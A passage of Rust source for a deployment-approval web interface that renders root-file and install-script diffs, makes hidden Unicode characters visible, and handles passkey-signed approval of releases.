/// short code, a diff against the live release's file (3 lines of context), a unit's
/// settings to look at, and a plain note for a `/usr/local/bin/` file.
fn root_section(new: &Result<Vec<(String, Vec<u8>)>, String>, live: &[(String, Vec<u8>)]) -> Option<String> {
    const HEAD: &str = "<section class=\"panel diff-panel o2\"><div class=\"panel-head\"><svg class=\"i warn\" aria-hidden=\"true\"><use href=\"#i-wait\"/></svg><h2>Root files <span class=\"muted\">(you'll confirm these again on the machine)</span></h2></div><div class=\"panel-body\">";
    // The artifact's root files couldn't be read: say so, never pretend there are none.
    let Ok(files) = new else {
        let e = new.as_ref().unwrap_err();
        return Some(format!(
            "{HEAD}<div class=\"warn-box\"><strong>The root files in this release's artifact couldn't be read</strong>: {e}. Check the artifact before approving.</div></div></section>"
        ));
    };
    // No root files: nothing to confirm on the machine.
    if files.is_empty() {
        return None;
    }
    let mut o = String::from(HEAD);
    let live_map: HashMap<&str, &[u8]> = live.iter().map(|(d, b)| (d.as_str(), b.as_slice())).collect();
    for (dest, bytes) in files {
        let sha = hex(&Sha256::digest(bytes));
        let code = gshank_core::rootfile::short_code(&sha).unwrap_or("????????");
        let text = String::from_utf8_lossy(bytes).to_string();
        let live_bytes = live_map.get(dest.as_str()).copied();
        let note = match live_bytes {
            None => "(new file)",
            Some(l) if l == bytes => "unchanged",
            Some(_) => "changed",
        };
        let _ = write!(o, "<div class=\"m-12-0-4\"><b>{} <span class=\"muted\">[{code}] {note}</span></b></div>", mono(dest));
        // An unchanged file installs nothing, so it is its one line.
        if note != "unchanged" {
            let live_text = live_bytes.map(|l| String::from_utf8_lossy(l).to_string());
            o.push_str(&root_diff_html(&root_diff(&text, live_text.as_deref())));
            if dest.starts_with("/etc/systemd/system/") {
                let look = gshank_core::rootfile::look_at(&text);
                if !look.is_empty() {
                    o.push_str("<div class=\"m-6-0-2\"><b>Settings to look at:</b></div>");
                    for la in &look {
                        let _ = write!(o, "<div>{} <span class=\"muted\">line {}: {}</span></div>", status("warn", "wait", &la.why), la.line, esc(&la.key));
                    }
                }
            } else if dest.starts_with("/usr/local/bin/") {
                o.push_str("<p class=\"muted m-6-0-0\">Root runs this if anything root runs calls it.</p>");
            }
        }
    }
    Some(format!("{o}</div></section>"))
}

/// A unified diff as the page shows it: each file's name, its hunks' heads muted, and every
/// line inside a hunk as content, whatever it starts with (only the lines before a file's
/// first "@@" are headers). With `visible`, control characters show as escapes, as root
/// files do, so a script can't hide a line from the reader.
fn diff_html(diff: &str, visible: bool) -> String {
    let mut o = String::from("<div class=\"diff\"><pre>");
    let show = |t: &str| if visible { esc(&visible_text(t)) } else { esc(t) };
    let mut in_hunk = false;
    // Split on '\n' only: `lines()` would drop a carriage return before it, unseen.
    for l in diff.strip_suffix('\n').unwrap_or(diff).split('\n') {
        if l.starts_with("diff --git ") {
            in_hunk = false;
        }
        if !in_hunk {
            if l.starts_with("@@") {
                in_hunk = true;
                let _ = write!(o, "<span class=\"ln c-muted\" data-s=\" \">{}</span>", show(l));
            } else if let Some(f) = l.strip_prefix("+++ b/") {
                let _ = write!(o, "<span class=\"ln\" data-s=\" \"><b>{}</b></span>", esc(f));
            } else if let Some(f) = l.strip_prefix("--- a/").filter(|_| deleted(diff, l)) {
                let _ = write!(o, "<span class=\"ln\" data-s=\" \"><b>{} (removed)</b></span>", show(f));
            } else if l.starts_with("old mode ") || l.starts_with("new mode ") || l.starts_with("new file mode ") || l.starts_with("deleted file mode ") {
                let _ = write!(o, "<span class=\"ln c-muted\" data-s=\" \">{}</span>", show(l));
            } else if l.starts_with("Binary files ") {
                // A root script is diffed as text, so this is only a shipped file such as an image.
                let tail = if visible { " Don't approve until you have read it another way." } else { "" };
                let _ = write!(o, "<span class=\"ln del\" data-s=\"!\"><b>{}: git can't show it as text.{tail}</b></span>", show(l));
            }
            continue;
        }
        let (cls, sign, rest) = match l.chars().next() {
            Some('+') => (" add", "+", &l[1..]),
            Some('-') => (" del", "−", &l[1..]),
            Some(' ') => ("", " ", &l[1..]),
            _ => ("", " ", l),
        };
        let _ = write!(o, "<span class=\"ln{cls}\" data-s=\"{sign}\">{}</span>", show(rest));
    }
    o.push_str("</pre></div>");
    o
}

/// Is the `--- a/…` header line `l` followed by `+++ /dev/null`: a file removed?
fn deleted(diff: &str, l: &str) -> bool {
    diff.split('\n').skip_while(|x| *x != l).nth(1) == Some("+++ /dev/null")
}

/// `t` with every character that hides or reorders what is read shown as an escape: control
/// characters but tab, bidi controls, and zero-width marks. The rest, `\` and non-ASCII
/// included, is left as written, so a shell script reads as itself.
fn visible_text(t: &str) -> String {
    let mut o = String::with_capacity(t.len());
    for ch in t.chars() {
        let hidden = (ch.is_control() && ch != '\t')
            || (ch.is_whitespace() && !ch.is_ascii())
            || matches!(
                ch,
                // Unicode's format characters (Cf), line and paragraph separators, and the variation selectors.
                '\u{ad}' | '\u{600}'..='\u{605}' | '\u{61c}' | '\u{6dd}' | '\u{70f}' | '\u{890}'..='\u{891}' | '\u{8e2}' | '\u{180e}'
                    | '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}' | '\u{2060}'..='\u{206f}' | '\u{fe00}'..='\u{fe0f}' | '\u{feff}'
                    | '\u{fff9}'..='\u{fffb}' | '\u{110bd}' | '\u{110cd}' | '\u{13430}'..='\u{1343f}' | '\u{1bca0}'..='\u{1bca3}'
                    | '\u{1d173}'..='\u{1d17a}' | '\u{e0000}'..='\u{e007f}' | '\u{e0100}'..='\u{e01ef}'
                    // Marks and fillers that draw nothing: the combining grapheme joiner, Khmer
                    // and Mongolian invisibles, the Hangul fillers and the blank braille cell.
                    | '\u{34f}' | '\u{115f}'..='\u{1160}' | '\u{17b4}'..='\u{17b5}' | '\u{180b}'..='\u{180f}' | '\u{2800}' | '\u{3164}' | '\u{ffa0}'
            );
        if hidden {
            let _ = write!(o, "\\u{{{:x}}}", ch as u32);
        } else {
            o.push(ch);
        }
    }
    o
}

/// Root step `r`'s script, from the build host: the diff since `last` (the commit of the last
/// step of this script sent to the same host), or the whole file on a first run or the same
/// commit. Kept per step; failures aren't kept.
async fn root_script(w: &Web, r: &db::RootStep, st: &gshank_statement::RootStep, repo: &str, last: Option<&str>) -> Result<Changes, String> {
    if let Some(c) = w.scripts.lock().unwrap_or_else(|e| e.into_inner()).get(&r.id) {
        return Ok(c.clone());
    }
    let Some(host) = w.app.host.clone() else { return Err("this server has no build host to read the script from".into()) };
    let Some(_busy) = Busy::take(&w.busy, (r.id, "rootscript")) else { return Err("still being read; reload in a moment".into()) };
    let from = last.filter(|l| *l != st.commit).map(str::to_string);
    let (id, project, repo, to, path) = (r.id, st.project.clone(), repo.to_string(), st.commit.clone(), st.script.clone());
    let got = tokio::task::spawn_blocking(move || host.script_changes(id, &project, &repo, from.as_deref(), &to, &path))
        .await
        .map_err(|e| e.to_string())
        .and_then(|r| r.map_err(|e| format!("{e:#}")));
    if let Ok(c) = &got {
        w.scripts.lock().unwrap_or_else(|e| e.into_inner()).insert(r.id, c.clone());
    }
    got
}

/// The script panel of a root step's page: what runs as root, read before approving.
fn root_script_html(c: &Result<Changes, String>, st: &gshank_statement::RootStep, last: Option<&str>, link: Option<String>, class: &str) -> String {
    let short = |c: &str| c.chars().take(12).collect::<String>();
    let what = match last {
        Some(l) if l != st.commit => format!("and deploy/ and scripts/: what changed since {}", mono(&short(l))),
        Some(_) => "and deploy/ and scripts/, whole: the same commit as last time".to_string(),
        None => "and deploy/ and scripts/, whole: its first run here".to_string(),
    };
    let gh = link.map(|u| format!(" <a href=\"{}\" rel=\"noreferrer\">Open it on GitHub</a>.", esc(&u))).unwrap_or_default();
    let body = match c {
        Ok(c) if c.deploy_diff.trim().is_empty() => format!("<p class=\"muted\">Nothing here changed since that commit.{gh}</p>"),
        Ok(c) => {
            let cut = if c.deploy_diff_truncated {
                format!("<div class=\"warn-box mb-12\"><strong>This is shortened.</strong> Read the rest before approving.{gh}</div>")
            } else {
                String::new()
            };
            format!("{cut}{}", diff_html(&c.deploy_diff, true))
        }
        Err(e) => format!("<div class=\"warn-box\"><strong>The script couldn't be shown here</strong>: {}. Read it before approving.{gh}</div>", esc(e)),
    };
    format!(
        "<section class=\"panel diff-panel{class}\" aria-labelledby=\"script-h\"><div class=\"panel-head\"><svg class=\"i warn\" aria-hidden=\"true\"><use href=\"#i-wait\"/></svg><h2 id=\"script-h\">The script <span class=\"muted\">{what}</span></h2></div><div class=\"panel-body\">{body}</div></section>"
    )
}

/// Does this page need the approver to tick "I have read the changes" before approving? Yes when
/// the install-script diff is shortened, or the changes couldn't be read at all.
fn needs_ack(c: &Result<Changes, String>) -> bool {
    match c {
        Ok(c) => c.deploy_diff_truncated,
        Err(_) => true,
    }
}

/// The folded detail of what changes (deploy-model §6): the shipped-file diff (the
/// Cargo.lock section rides in it, since the lockfile is one of the changed files), the
/// third-party download list, and the commit list — each folded, each with a one-line
/// summary that says what is inside and how much.
fn changes_html(c: &Result<Changes, String>, live: Option<&db::Deployment>, commit: &str, repo_link: Option<String>, fetch: &[gshank_core::FetchRecord]) -> String {
    let mut o = String::new();
    let since = live.map(|l| format!("since {}", mono(&l.release))).unwrap_or_else(|| "in this first release".into());
    let link = repo_link.map(|u| format!(" <a href=\"{}\" rel=\"noreferrer\">See the commit on GitHub</a>.", esc(&u))).unwrap_or_default();
    let c = match c {
        Ok(c) => c,
        Err(e) => {
            let _ = write!(
                o,
                "<section class=\"block o1\"><h2>What changes</h2><div class=\"warn-box\"><strong>The changes in this release couldn't be read</strong>: {}. That includes its install scripts and the files it ships, which run on the machine. Check commit {} yourself before approving.{link}</div></section>",
                esc(e),
                mono(commit)
            );
            return o;
        }
    };
    // The Cargo.lock section, folded: nested in the shipped-file fold when the shipped
    // files change, otherwise its own fold in the same place.
    let deps = if let Some(why) = &c.dependencies_unknown {
        format!(
            "<details class=\"stmt\"><summary><svg class=\"i chev\" aria-hidden=\"true\"><use href=\"#i-chev\"/></svg>Cargo.lock: its changes couldn't be worked out</summary><section class=\"block o6\"><h2>Dependencies</h2><div class=\"warn-box\">Dependency changes couldn't be worked out: {}.</div></section></details>",
            esc(why)
        )
    } else if !c.dependencies.is_empty() {
        let n = c.dependencies.len() + c.dependencies_more;
        let mut s = format!(
            "<details class=\"stmt\"><summary><svg class=\"i chev\" aria-hidden=\"true\"><use href=\"#i-chev\"/></svg>Cargo.lock: {n} crate{} changed</summary><section class=\"block o6\"><h2>Dependencies <span class=\"muted\">{n} crate{} changed</span></h2><dl class=\"kv\">",
            if n == 1 { "" } else { "s" },
            if n == 1 { "" } else { "s" }
        );
        for (name, old, new) in &c.dependencies {
            let dd = match (old.is_empty(), new.is_empty()) {
                (true, _) => format!("{} <span class=\"new\">New</span>", esc(new)),
                (_, true) => format!("<span class=\"from\">{}</span> <span class=\"muted\">removed</span>", esc(old)),
                _ => format!("<span class=\"from\">{}</span><svg class=\"i muted\" aria-hidden=\"true\"><use href=\"#i-arrow\"/></svg>{}", esc(old), esc(new)),
            };
            let _ = write!(s, "<dt>{}</dt><dd class=\"num\">{dd}</dd>", esc(name));
        }
        if c.dependencies_more > 0 {
            let _ = write!(s, "<dt class=\"muted\">and {} more</dt><dd></dd>", c.dependencies_more);
        }
        s.push_str("</dl></section></details>");
        s
    } else {
        String::new()
    };
    if !c.deploy_files.is_empty() {
        let n = c.deploy_files.len();
        let _ = write!(
            o,
            "<details class=\"stmt\"><summary><svg class=\"i chev\" aria-hidden=\"true\"><use href=\"#i-chev\"/></svg>{n} shipped file{} changed, {since} — read this first, it runs on the machine</summary><section class=\"block o1\"><h2>The install scripts and shipped files</h2>",
            if n == 1 { "" } else { "s" }
        );
        o.push_str("<dl class=\"kv mb-12\">");
        for (f, a, d) in &c.deploy_files {
            let _ = write!(o, "<dt>{}</dt><dd class=\"num\"><span class=\"c-add\">+{a}</span> <span class=\"c-del\">−{d}</span></dd>", esc(f));
        }
        o.push_str("</dl>");
        if c.deploy_diff_truncated {
            let _ = write!(o, "<div class=\"warn-box mb-12\"><strong>The diff below is shortened.</strong> Read the rest before approving.{link}</div>");
        }
        o.push_str(&diff_html(&c.deploy_diff, false));
        o.push_str("</section></details>");
        o.push_str(&deps);
    } else {
        let _ = write!(o, "<section class=\"block o1\"><h2>The install scripts didn't change <span class=\"muted\">{since}</span></h2></section>");
        o.push_str(&deps);
    }
    // The third-party download list (sizes and fingerprints) before the commit list: the
    // concrete files first, the index of commits after.
    if !fetch.is_empty() {
        o.push_str(&fetch_section(fetch));
    }
    let n = c.commits.len();
    let _ = write!(
        o,
        "<details class=\"stmt\"><summary><svg class=\"i chev\" aria-hidden=\"true\"><use href=\"#i-chev\"/></svg>What changed: {n} commit{} {since}, newest first</summary><section class=\"block o5\"><h2>The commits</h2><ul class=\"commits\" role=\"list\">",
        if n == 1 { "" } else { "s" }
    );
    for (h, s) in &c.commits {
        let _ = write!(o, "<li><span class=\"mono\">{}</span><span>{}</span></li>", esc(h), esc(s));
    }
    if c.commits_more {
        o.push_str("<li><span></span><span class=\"muted\">…and more</span></li>");
    }
    o.push_str("</ul></section></details>");
    o
}

/// `git@github.com:o/r.git` or `https://github.com/o/r(.git)` → the commit's page.
fn github_commit(repo: &str, commit: &str) -> Option<String> {
    github_path(repo).map(|path| format!("https://github.com/{path}/commit/{commit}"))
}

async fn approve_page(State(w): State<Web>, h: HeaderMap, UrlPath(id): UrlPath<i64>) -> Response {
    let found = w
        .app
        .blocking(move |c| {
            let d = db::deployments(c, Some(id), 1)?.into_iter().next();
            let env = match &d {
                Some(d) => db::env(c, &d.env)?,
                None => None,
            };
            let live = match &env {
                Some(e) => db::live_deployment(c, &e.name)?,
                None => None,
            };
            let waiting: i64 = db::waiting_count(c)?;
            // The "same build first" gate: if this env has one, the newest healthy deploy
            // of this very artifact on the other env, if there is one.
            let gate = match env.as_ref().and_then(|e| e.needs_same_build.clone()) {
                Some(other) => {
                    let met = match d.as_ref() {
                        Some(d) => db::healthy_deployment_of(c, &other, &d.artifact)?,
                        None => None,
                    };
                    Some((other, met))
                }
                None => None,
            };
            // The "at least build" gate: what the other env is live on, and the floor.
            let at_least = env.as_ref().map(|e| db::AtLeastGate::load(c, e)).transpose()?.flatten();
            // The build's [deploy] section, for the page's flags.
            let build = match d.as_ref().and_then(|d| d.build) {
                Some(bid) => db::builds(c, Some(bid), 1)?.into_iter().next(),
                None => None,
            };
            // What the release that is live now fetched, to compare its download list with:
            // a file the previous release didn't fetch, or a different checksum for the same
            // file, is a red flag on this page.
            let live_fetch: Vec<gshank_core::FetchRecord> =
                live.as_ref().and_then(|l| l.build).map(|bid| db::builds(c, Some(bid), 1)).transpose()?.into_iter().flatten().next().map(|b| b.fetch).unwrap_or_default();
            // The flags of the release going out: every successful build of the project
            // between the build that is live now (exclusive) and this deployment's build
            // (inclusive). A skipped release's migration and notes are not hidden by the
            // release deployed on top of it.
            let declared: (Vec<String>, Vec<String>) = match (&d, &env, &live, &build) {
                (Some(d), Some(e), Some(l), Some(b)) => {
                    let own = (b.migrations.clone().into_iter().collect(), b.notes.clone());
                    match (l.build, d.build) {
                        (Some(a), Some(t)) if a < t => db::release_flags_between(c, &e.project, a, t)?,
                        _ => own,
                    }
                }
                (_, _, _, Some(b)) => (b.migrations.clone().into_iter().collect(), b.notes.clone()),
                _ => (vec![], vec![]),
            };
            let now_fetch: Vec<gshank_core::FetchRecord> = build.as_ref().map(|b| b.fetch.clone()).unwrap_or_default();
            Ok((d, env, live, waiting as usize, db::passkeys(c)?, db::projects(c)?, gate, at_least, declared, live_fetch, now_fetch))
        })
        .await;
    let (d, env, live, wait_n, keys, projects, gate, at_least, declared, live_fetch, now_fetch) = match found {
        Ok((Some(d), Some(e), l, n, k, p, g, a, x, lf, nf)) => (d, e, l, n, k, p, g, a, x, lf, nf),
        Ok(_) => return plain(StatusCode::NOT_FOUND, "No such deployment."),
        Err(e) => return plain(StatusCode::INTERNAL_SERVER_ERROR, &format!("{e:#}")),
    };
    let host = capital(&env.host);
    let live = live.filter(|l| l.id != d.id);
    let mut body = format!("<main>{}", crumbs("/deploys", "Deploys", &format!("Deployment {id}")));

    if d.state != "waiting_approval" {
        let _ = write!(
            body,
            "<div class=\"ap-head\">{}<h1>{} {} on {}</h1>{}{}<p>{}</p></div>",
            ap_for(&env.project),
            esc(&env.project),
            mono(&d.release),
            esc(&host),
            outcome_status(&d),
            says(&env.project, d.why.as_deref()),
            esc(d.message.as_deref().unwrap_or(""))
        );
        if waiting_for_you(&d) {
            body.push_str(&root_answer(&d, &host));
            body.push_str(&cancel_form(d.id));
        }
        if let Some(s) = &d.statement {
            let _ = write!(
                body,
                "<div class=\"panel folds\"><details class=\"stmt\"><summary><svg class=\"i chev\" aria-hidden=\"true\"><use href=\"#i-chev\"/></svg>The statement that was sent</summary><pre>{}</pre></details></div>",
                esc(s)
            );
        }
        body.push_str("</main>");
        return page(mesh_nav(&w).await, &format!("Deploy {id}"), "deploys", wait_n, &who(&h), &body).into_response();
    }

    let prepared = fresh_statement(&w, &d, &env).await;
    let parsed: Option<Deploy> = prepared.as_ref().ok().and_then(|s| match Statement::parse(s) {
        Ok(Statement::Deploy(x)) => Some(x),
        _ => None,
    });
    // Everything shown comes from the statement the approver signs, when there is one.
    let (release, hotfix) = parsed.as_ref().map(|x| (x.release.clone(), x.hotfix)).unwrap_or((d.release.clone(), d.hotfix));
    let replaces = live.as_ref().map(|l| format!(" It replaces {}, live since {}.", mono(&l.release), time(l.finished_ms.unwrap_or(l.created_ms)))).unwrap_or_default();
    // The machine's status report, fetched before the summary line so the line can carry
    // its quiet hours (deploy-model §6 says the one line names release, target, when and
    // quiet hours). The same answer is the machine's last report, folded near the end.
    let report = machine_status(&w, &env).await;
    let q = report.as_ref().and_then(|(v, _)| v["detail"]["envs"][&env.name].get("quiet").cloned());
    let now_s = now_ms() / 1000;
    let when = deploy_when(q.as_ref(), now_s);
    let (e2, id2) = (d.env.clone(), d.id);
    let newer = newer_tag(w.app.blocking(move |c| db::newer_waiting(c, &e2, id2)).await.unwrap_or(None));
    let _ = write!(
        body,
        "<div class=\"ap-head\">{}<h1>{} {} {} <svg class=\"i\" role=\"img\" aria-label=\"to\"><use href=\"#i-arrow\"/></svg> {}, {}</h1>{}{}<p>{} asked for this at {}.{replaces}</p><p class=\"ident\">{}.</p>{newer}",
        ap_for(&env.project),
        if hotfix { "Hotfix" } else { "Install" },
        esc(&env.project),
        mono(&release),
        esc(&host),
        when,
        status("warn", "wait", "Waiting for you"),
        says(&env.project, d.why.as_deref()),
        esc(&asker(&d.requested_by, &w.cfg.approver)),
        time(d.created_ms),
        ident(&d)
    );
    // The flags, straight under the one-line summary (deploy-model §6): one line per real
    // flag — declared migrations, the gates (met or not), a hotfix, shipped files,
    // unreadable changes — all in one block. "Routine" only when none apply. The gate
    // reports are the target's, so a taken-over server could skip them; saying so keeps
    // that in view. The machine's quiet hours ride in the summary line; when that line
    // carried none, quiet_line has only its muted far-off note to add.
    if let Some(q) = &q
        && when == "now"
        && let Some(line) = quiet_line(&host, q, now_s)
    {
        body.push_str(&line)
    }
    let changes = release_changes(&w, &d, &env, live.as_ref()).await;
    // The release's root files, read from its artifact (docs/apply-root.md §3), and the
    // same release's files in the live artifact to diff against. A live artifact that
    // can no longer be read is treated as empty: every file then shows in full, which
    // says more, never less.
    let read_root = |art: String| {
        let path = w.app.artifacts.join(format!("{}.tar.zst", art.trim_start_matches("blake3:")));
        async move { tokio::task::spawn_blocking(move || root_files(&path)).await.map_err(|e| e.to_string()).and_then(|r| r.map_err(|e| format!("{e:#}"))) }
    };
    let root_now = read_root(d.artifact.clone()).await;
    let root_live = match live.as_ref() {
        Some(l) => read_root(l.artifact.clone()).await.unwrap_or_default(),
        None => vec![],
    };
    let root_change = root_now.as_ref().is_ok_and(|now| {
        let live_map: HashMap<&str, &[u8]> = root_live.iter().map(|(d, b)| (d.as_str(), b.as_slice())).collect();
        now.iter().any(|(d, b)| live_map.get(d.as_str()).is_none_or(|l| *l != b.as_slice()))
    });
    let flags = Flags {
        migrations: declared.0,
        // Counted in the flags block; their text is its own section after the diffs.
        notes: declared.1.clone(),
        fetch: now_fetch.clone(),
        fetch_new: fetch_changed(&live_fetch, &now_fetch),
        root_change,
        replaces_tool: w.cfg.every_session_projects.contains(&env.project),
        gate: gate.as_ref().map(|(other, met)| {
            let state = match met {
                // Plain text: the line is escaped as a whole, so a <time> tag would show as text.
                Some(m) => format!("met (deployed {} UTC, reported by Greenshank)", &gshank_core::time::rfc3339(m.finished_ms.unwrap_or(m.created_ms).max(0) as u64)[11..16]),
                None => "not met".to_string(),
            };
            (other.as_str(), state)
        }),
        at_least: at_least.as_ref().map(|g| {
            let state = if g.met() {
                match &g.live {
                    Some((id, release, _)) => format!("met (running build {id} ({release}), reported by Greenshank)"),
                    None => "met (reported by Greenshank)".to_string(),
                }
            } else {
                format!("not met ({}), reported by Greenshank", g.refusal())
            };
            (format!("Needs build {} or newer running on {}", g.needed, g.other), state)
        }),
        hotfix,
        host: &host,
        files_changed: matches!(&changes, Ok(c) if !c.deploy_files.is_empty()),
        changes_unread: !changes.is_ok(),
        off_main: off_main(&changes),
    };
    body.push_str(&release_flags(&flags));
    body.push_str("</div><div class=\"ap-grid\"><div class=\"ap-main\">");
    // A phone shows them in the o1..o7 order: what happens, the root diff, notes, what
    // changed, the tick box, the build, then Approve pinned at the foot.
    // Root files or notes are read before approving: then Approve isn't pinned at the foot
    // of a phone's screen, but follows them.
    let root_html = root_section(&root_now, &root_live);
    let pin = if root_html.is_some() || !declared.1.is_empty() { " unpinned" } else { "" };
    if let Some(html) = root_html {
        body.push_str(&html);
    }
    body.push_str(&notes_section(&declared.1));
    let repo = projects.iter().find(|p| p.name == env.project).map(|p| p.repo.clone()).unwrap_or_default();
    body.push_str("<div class=\"panel folds o4\">");
    body.push_str(&changes_html(&changes, live.as_ref(), &d.commit, github_commit(&repo, &d.commit), &flags.fetch));
    body.push_str(&last_report(&host, report.as_ref()));
    body.push_str("</div>");
    let ack_needed = needs_ack(&changes) && prepared.is_ok() && !keys.is_empty();
    if ack_needed {
        body.push_str("<label class=\"ack o5\" for=\"ack\"><input type=\"checkbox\" id=\"ack\"> I have read the install-script changes in full</label>");
    }
    let build_facts = match d.build {
        Some(b) => format!("<li><svg class=\"i\" aria-hidden=\"true\"><use href=\"#i-good\"/></svg><span>Release build <a href=\"/b/{b}\">#{b}</a> passed.</span></li>"),
        None => String::new(),
    };
    let _ = write!(
        body,
        "<section class=\"panel o6\" aria-labelledby=\"build-h\"><div class=\"panel-head\"><h2 id=\"build-h\">Build</h2></div><div class=\"panel-body\"><ul class=\"facts\" role=\"list\">{build_facts}{}</ul></div></section>",
        hash_box(&d.artifact)
    );
    body.push_str("</div><aside class=\"ap-side\" aria-label=\"Decision\">");

    let stmt = match &prepared {
        Ok(s) => format!(
            "<details class=\"stmt\"><summary><svg class=\"i chev\" aria-hidden=\"true\"><use href=\"#i-chev\"/></svg>Show the exact statement</summary><p>Your passkey signs exactly this text. {} checks it line by line before installing anything.</p><pre>{}</pre></details>",
            esc(&host),
            esc(s)
        ),
        Err(_) => String::new(),
    };
    // What happens: what the machine runs now, the approval window, and what it does after.
    let now_line = match live.as_ref() {
        Some(l) => format!(
            "<div class=\"sum-line\"><svg class=\"i good\" aria-hidden=\"true\"><use href=\"#i-good\"/></svg><span>Running {} since {}</span></div>",
            mono(&l.release),
            date(l.finished_ms.unwrap_or(l.created_ms))
        ),
        None => format!("<div class=\"sum-line\">{}<span>Nothing deployed by Greenshank yet</span></div>", icon("wait")),
    };
    let window = match parsed.as_ref() {
        Some(x) => {
            let (from, to, now) = (d.created_ms, (x.not_after * 1000) as i64, now_ms() as i64);
            let used = if to > from { ((now - from) * 100 / (to - from)).clamp(0, 100) } else { 100 };
            format!(
                "<section class=\"sum-sec\"><h2>Approval window</h2><div class=\"sum-line\"><svg class=\"i warn\" aria-hidden=\"true\"><use href=\"#i-wait\"/></svg><span>Closes at {}</span></div><svg class=\"window-bar\" viewBox=\"0 0 100 6\" preserveAspectRatio=\"none\" aria-hidden=\"true\"><rect class=\"rest\" width=\"100\" height=\"6\"/><rect class=\"used\" width=\"{used}\" height=\"6\"/></svg><div class=\"window-scale\"><span>{}</span><span>Closes</span></div></section>",
                time(to),
                time(from)
            )
        }
        None => String::new(),
    };
    let _ = write!(
        body,
        "<section class=\"panel side-panel o1\"><section class=\"sum-sec\"><h2>{h} now</h2>{now_line}</section>{window}<section class=\"sum-sec\"><h2>After installing</h2><p>{h} checks your passkey itself, then installs and runs the release's <span class=\"mono\">health.sh</span>.</p><p>If the check fails, it puts {} back and locks itself; for an app that changes its database, it locks without rolling back. This page shows the result when it arrives.</p></section>{stmt}</section>",
        live.as_ref().map(|l| mono(&l.release)).unwrap_or_else(|| "the previous release".into()),
        h = esc(&host)
    );

    let creds: Vec<String> = keys.iter().map(|k| k.credential_id.clone()).collect();
    let reject_challenge = passkey::challenge_for(&reject_text(&d));
    let common = format!(
        "id=\"actions\" data-reject-challenge=\"{reject_challenge}\" data-rpid=\"{}\" data-host=\"{}\" data-creds=\"{}\" data-approve-url=\"/d/{id}/approve\" data-reject-url=\"/d/{id}/reject\" data-state-url=\"/d/{id}/state\"",
        esc(&w.rp_id),
        esc(&host),
        esc(&creds.join(","))
    );
    let reject_btn = "<div class=\"row\"><button class=\"house-btn\" id=\"rejectBtn\">Reject</button></div>";
    let live_region = "<div class=\"expires\" id=\"expires\" aria-live=\"polite\">";
    match (&prepared, keys.is_empty()) {
        // The demo: the button as it looks, but off, and why. No passkey, no challenge, no script.
        _ if w.demo => {
            let _ = write!(
                body,
                "<div class=\"actions panel o7 unpinned\"><div class=\"warn-box\"><b>Demo: approving is off.</b> On a real server this button asks for your passkey, and {} checks its signature before installing anything. Here nothing is signed or sent.</div><button class=\"house-btn house-btn-primary w-full\" type=\"button\" disabled><svg class=\"i\" aria-hidden=\"true\"><use href=\"#i-token\"/></svg><span>{}</span></button></div>",
                esc(&host),
                if hotfix { "Approve hotfix with passkey" } else { "Approve with passkey" }
            );
        }
        (_, true) => body
            .push_str("<div class=\"warn-box o7\">No passkey is registered yet. <a href=\"/passkeys\">Register one</a>, and pin it on each gated machine, before approving.</div>"),
        (Ok(statement), false) => {
            let disabled = if ack_needed { " disabled" } else { "" };
            let _ = write!(
                body,
                "<div class=\"actions panel o7{pin}\" {common} data-challenge=\"{}\"><div id=\"actBody\" tabindex=\"-1\"><button class=\"house-btn house-btn-primary w-full\" id=\"approveBtn\"{disabled}><svg class=\"i\" aria-hidden=\"true\"><use href=\"#i-token\"/></svg><span id=\"approveLabel\">{}</span></button></div>{reject_btn}<noscript><p class=\"warn-box\">Approving needs JavaScript and your passkey: turn JavaScript on for this page.</p></noscript>{live_region}Approval window closes at {}.</div></div>",
                passkey::challenge_for(statement),
                if hotfix { "Approve hotfix with passkey" } else { "Approve with passkey" },
                time(parsed.as_ref().map(|x| (x.not_after * 1000) as i64).unwrap_or(0))
            );
        }
        (Err(e), false) => {
            let detail = format!("{e:#}");
            let unreachable = ["ssh", "no report", "did not answer", "Connection", "connect to host", "timed out"].iter().any(|k| detail.contains(k));
            let why = if unreachable {
                format!("Greenshank can't reach {} right now, so this deploy can't be approved yet. Nothing was sent. Try again in a minute, or reject it.", esc(&host))
            } else {
                "Greenshank couldn't get this deploy ready to approve. Nothing was sent. Reload to try again, or reject it.".to_string()
            };
            let _ = write!(
                body,
                "<div class=\"actions panel o7\" {common}><div class=\"warn-box\">{why}<details class=\"mt-6\"><summary>What went wrong</summary><pre class=\"log mt-6\">{}</pre></details></div><div id=\"actBody\" tabindex=\"-1\"></div>{reject_btn}{live_region}</div></div>",
                esc(&detail)
            );
        }
    }
    body.push_str("</aside></div></main>");
    page(mesh_nav(&w).await, &format!("{} {id}", if hotfix { "Approve hotfix" } else { "Approve deploy" }), "deploys", wait_n, &who(&h), &body).into_response()
}

/// A deployment's state, for the approval page to follow after approving.
/// The step a running build is on and how long it has been on it, from its log's last
/// step line (`HH:MM:SS <step> ...`; "still running" lines don't start a step).
fn current_step(log: &str, now_ms: u64) -> Option<String> {
    let line = log.lines().rev().find(|l| !l.contains(": still running, "))?;
    let (t, rest) = line.split_at_checked(8)?;
    let mut p = t.split(':').map(|x| x.parse::<u64>().ok());
    let (Some(Some(h)), Some(Some(m)), Some(Some(s)), None) = (p.next(), p.next(), p.next(), p.next()) else { return None };
    let at = h * 3600 + m * 60 + s;
    let age = (now_ms / 1000 % 86_400 + 86_400 - at) % 86_400;
    let step = rest.trim_start().split(" (").next().unwrap_or("").split(": ").next().unwrap_or("");
    Some(format!("{step}, for {}", gshank_core::time::human_duration(age * 1000)))
}

/// A build's state and its log so far, for the build page to follow while it runs.
fn size_text(n: u64) -> String {
    match n {
        n if n >= 1 << 20 => format!("{:.1} MB", n as f64 / (1u64 << 20) as f64),
        n if n >= 1 << 10 => format!("{} KB", n >> 10),
        n => format!("{n} bytes"),
    }
}

/// One file of a stored release: only a path the build's own file list names,
/// read from the server's copy of the artifact.
/// A file path made safe for a link, each byte outside the unreserved set percent-encoded
/// (a `#`, `?` or `%` in a name would otherwise break the link); `/` stays.
fn url_path(p: &str) -> String {
    p.bytes().map(|b| if b.is_ascii_alphanumeric() || b"-._~/".contains(&b) { (b as char).to_string() } else { format!("%{b:02X}") }).collect()
}

/// The build page's "Download all as .zip", when the release fits in one and every path
/// unpacks as itself on Windows; otherwise the per-file links alone.
fn zip_button(b: &db::Build) -> String {
    if crate::package::zip_refusal(&b.files, &crate::package::zip_top(&b.project, &b.release), crate::package::FILE_MAX).is_some() {
        return String::new();
    }
    let total: u64 = crate::package::zip_files(&b.files).iter().map(|f| f.size).sum();
    format!(
